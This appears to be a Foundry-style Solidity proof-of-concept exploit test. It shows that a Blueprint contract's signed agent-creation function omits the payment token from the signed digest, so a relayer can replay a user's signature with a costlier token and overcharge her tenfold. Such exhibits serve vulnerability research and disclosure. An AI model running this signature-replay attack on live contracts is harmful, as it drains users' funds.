// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9017_L11b1_r3 is ExhibitHarness {
    MockERC20 public tokenB;

    function _setupPayments() internal {
        tokenB = new MockERC20();
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(tokenB));
        blueprint.setCreateAgentTokenCost(address(tokenB), 1000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("broken_invariant", 1);

        _setupPayments();

        // Alice: normal user wanting a gasless agent creation paid in mockToken
        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        mockToken.mint(alice, 10_000e18);
        tokenB.mint(alice, 10_000e18);
        vm.startPrank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
        tokenB.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        // Alice signs the EIP-712 digest (binds projectId/proposal/serverURL only,
        // NOT the payment token) and hands it to a relayer
        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        (bytes memory sig, address signer) = generateSignature(pid, proposal, url);
        assertEq(signer, alice, "signer mismatch");

        // register impact watchers BEFORE funds move
        address attacker = address(0xBAD);
        _attacker(attacker);
        _victim(alice);
        _protocol(address(blueprint));
        _measureToken(address(tokenB));

        uint256 aliceTokenBBefore = tokenB.balanceOf(alice);
        uint256 aliceMockBefore = mockToken.balanceOf(alice);
        uint256 feeWalletBefore = tokenB.balanceOf(blueprint.feeCollectionWalletAddress());

        // Attacker (malicious/careless relayer) replays Alice's exact signature but
        // substitutes tokenAddress = tokenB, whose create-agent cost is 10x higher
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithTokenWithSig(
            pid, proposal, workerAddress, url, address(tokenB), sig
        );

        // Agent was created and Alice was charged 1000e18 of tokenB instead of 100e18 of mockToken
        assertNotEq(reqId, bytes32(0), "agent not created");

        uint256 aliceTokenBAfter = tokenB.balanceOf(alice);
        uint256 aliceMockAfter = mockToken.balanceOf(alice);
        uint256 feeWalletAfter = tokenB.balanceOf(blueprint.feeCollectionWalletAddress());

        // Exact delta assertions proving the substitution harm
        assertEq(aliceTokenBBefore - aliceTokenBAfter, 1000e18, "Alice not overcharged on tokenB");
        assertEq(aliceMockBefore, aliceMockAfter, "intended token untouched");
        assertEq(feeWalletAfter - feeWalletBefore, 1000e18, "fee wallet did not receive substituted-token payment");

        // Explicitly declare the measured harm amount
        _impact("fund_loss", 1000e18);
        _impact("victim_loss_amount", 1000e18);
    }
}
